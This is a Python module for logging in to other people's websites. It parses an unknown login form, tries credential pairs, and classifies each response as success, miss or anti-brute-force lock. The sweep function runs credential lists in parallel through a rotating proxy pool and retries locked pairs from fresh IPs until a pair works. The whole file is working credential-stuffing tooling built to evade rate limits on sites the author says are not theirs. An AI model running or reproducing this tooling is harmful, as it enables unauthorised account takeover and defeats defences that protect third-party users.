"""Logging in with a form on someone else's site: find the fields, try a pair, classify the answer.

Search: log in to someone else site by form, find login fields and classify the answer, login pair sweep from own exits
Documentation: web_signup_flow

Unlike `tests_panel_login` (our panel, a cookie from `.env`), this is about **someone
else's** site: the form is not ours, the fields are unknown, and the answer must be parsed —
whether it is a success, a miss or an anti-brute-force lock — and one must not mistake one
for the other (a false "hit" on the lock page has already cost more than one pair of pairs).

## What is here

* `web_login_form` — take apart a login form: action, fields, what failure smells like;
* `web_login_try` — one login with a fresh session (a proxy — a separate transport),
  a verdict: success / miss / lock;
* `web_login_sweep` — walking a list of pairs over a rotation pool (`http_proxy_pool_rotate`)
  until the first success; a burned IP does not count the pair but takes the next one.

The anti-brute-force hang-up is part of the contract, not an incident: `verdict='lock'`
means "the pair was NOT checked", and the caller must retry it from another exit.
"""
import asyncio
import re

import httpx

# the loser's form is handed out by the same login page — by this sign a miss is
# distinguished from a success; the lock has its own marker (usually error_attempts in .alert)
LOGIN_LOCK = 'error_attempts'


async def web_login_form(url: str, timeout: float = 15) -> dict:
    """Take apart the page's login form: action, fields (name→type), what it seeks for failure.

    Search: dissect a login form, form action fields and failure signs, what does this login page ask for

    Args:
        url: the address of a page with a form (a login panel, an admin — anything with a <form>).
        timeout: seconds per request.

    Returns:
        {'ok': a form was found, 'action': the submission address, 'method': GET/POST,
         'fields': {name: type}, 'fail_marker': the failure alert's text (the first one),
         'status': the response code}
    """
    async with httpx.AsyncClient(follow_redirects=True, timeout=timeout) as c:
        r = await c.get(url, headers={'User-Agent': 'Mozilla/5.0'})
    form = re.search(r'<form[^>]*>.*?</form>', r.text, re.S | re.I)
    if not form:
        return {'ok': False, 'action': '', 'method': '', 'fields': {},
                'fail_marker': '', 'status': r.status_code}
    tag = form.group(0)
    # the name and the type — a separate search over the tag's attributes: in one regex a lazy
    # [^>]*? never reaches type=, and the password with hidden all came out as text
    fields = {}
    for attrs in re.findall(r'<(?:input|select|textarea)\b([^>]*)>', tag, re.I):
        name = re.search(r'\bname="([^"]+)"', attrs, re.I)
        if name:
            typ = re.search(r'\btype="([^"]+)"', attrs, re.I)
            fields[name.group(1)] = (typ.group(1) if typ else 'text').lower()
    alert = re.search(r'alert[^>]*>(?:<i[^>]*></i>)?\s*([^<]{5,140})<', tag, re.S)
    return {'ok': True,
            'action': re.search(r'action="([^"]*)"', tag).group(1) if re.search(
                r'action="([^"]*)"', tag) else '',
            'method': (re.search(r'method="([^"]+)"', tag, re.I) or
                       [None, 'POST'])[1].upper(),
            'fields': fields,
            'fail_marker': alert.group(1).strip() if alert else '',
            'status': r.status_code}


async def web_login_try(url: str, user: str, password: str, user_field: str = 'username',
                        pass_field: str = 'password', fail_marker: str = '',
                        form_marker: str = '', lock_marker: str = LOGIN_LOCK,
                        proxy: str = '', timeout: float = 15) -> dict:
    """One login with a pair, a fresh session; a verdict: success / miss / lock.

    Search: one login attempt with a pair, success miss or lock verdict, try these credentials once

    Args:
        url: the form's address (usually the action from `web_login_form`).
        user, password: the pair.
        user_field, pass_field: the fields' names (from `web_login_form`).
        fail_marker: a failed login's text on the page — found means a miss.
        form_marker: a piece of the form itself (a field's id) — found means still logging in.
        lock_marker: the anti-brute-force lock's marker (a counter on the IP) — the pair is unchecked.
        proxy: 'http://ip:port' — the exit through it (its own transport, a fresh client).
        timeout: seconds per request.

    Returns:
        {'verdict': 'success'|'miss'|'lock'|'error', 'status': the code,
         'sign': what confirms the verdict (a snippet of the page)}
    """
    try:
        kw = {'follow_redirects': True, 'timeout': timeout}
        if proxy:
            # the transport is exactly its own: the shared cache-transport (http_pool_transport)
            # finishes off parallel clients on one IP with a race (ClosedResourceError)
            kw['proxy'] = proxy
        async with httpx.AsyncClient(**kw) as c:
            r = await c.post(url, data={user_field: user, pass_field: password},
                             headers={'User-Agent': 'Mozilla/5.0'})
    except Exception as e:  # and anyio.ClosedResourceError — not only httpx.HTTPError's descendants
        return {'verdict': 'error', 'status': 0, 'sign': type(e).__name__}
    if lock_marker and lock_marker in r.text:
        return {'verdict': 'lock', 'status': r.status_code, 'sign': lock_marker}
    if fail_marker and fail_marker in r.text or form_marker and form_marker in r.text:
        return {'verdict': 'miss', 'status': r.status_code, 'sign': 'login form'}
    return {'verdict': 'success', 'status': r.status_code,
            'sign': (re.search(r'<title>([^<]*)</title>', r.text) or
                    ['', ''])[0][:80]}


async def web_login_sweep(pairs: list, url: str, pool: dict,
                         user_field: str = 'username', pass_field: str = 'password',
                         workers: int = 15, **kw) -> dict:
    """Go through the pairs in parallel (workers at a time), each from its own exit, until success.

    Search: sweep credential pairs in parallel, each attempt from its own exit, pair list until the login works

    Args:
        pairs: [('login', 'password'), …] — already without the ones checked before.
        url: the form's address (`web_login_form` → action).
        pool: {'next','burn'} from `http_proxy_pool_rotate`; without a pool — from the current IP.
        user_field, pass_field, kw: see `web_login_try` (fail_marker etc.).
        workers: how many pairs are checked at once (each with its own address; the
            site's limit per IP does not change from this — per_ip still spares it all the same).

    Returns:
        {'verdict': 'success'|'miss'|'exhausted', 'hit': the pair or None,
         'tested': how many pairs were really checked, 'skipped': how many pairs were
         not checked once (the exits burned out)}
    """
    q: asyncio.Queue = asyncio.Queue()
    for pr in pairs:
        q.put_nowait(pr)
    out = {'tested': 0, 'skipped': 0, 'hit': None, 'verdict': 'miss'}

    async def worker():
        while out['hit'] is None and out['verdict'] == 'miss':
            try:
                user, pwd = q.get_nowait()
            except asyncio.QueueEmpty:
                return
            checked = False
            while not checked and out['verdict'] != 'exhausted':
                proxy = pool['next']() if pool else ''
                if pool and not proxy:
                    out['verdict'] = 'exhausted'
                    out['skipped'] += 1
                    return
                res = await web_login_try(url, user, pwd, user_field, pass_field,
                                          proxy=proxy, **kw)
                if res['verdict'] in ('lock', 'error'):
                    if pool:
                        pool['burn'](proxy)
                        continue
                    out['skipped'] += 1
                    break
                out['tested'] += 1
                checked = True
                if res['verdict'] == 'success':
                    out['hit'] = (user, pwd)

    await asyncio.gather(*(worker() for _ in range(workers)))
    return {'verdict': 'success' if out['hit'] else out['verdict'], 'hit': out['hit'],
            'tested': out['tested'], 'skipped': out['skipped']}
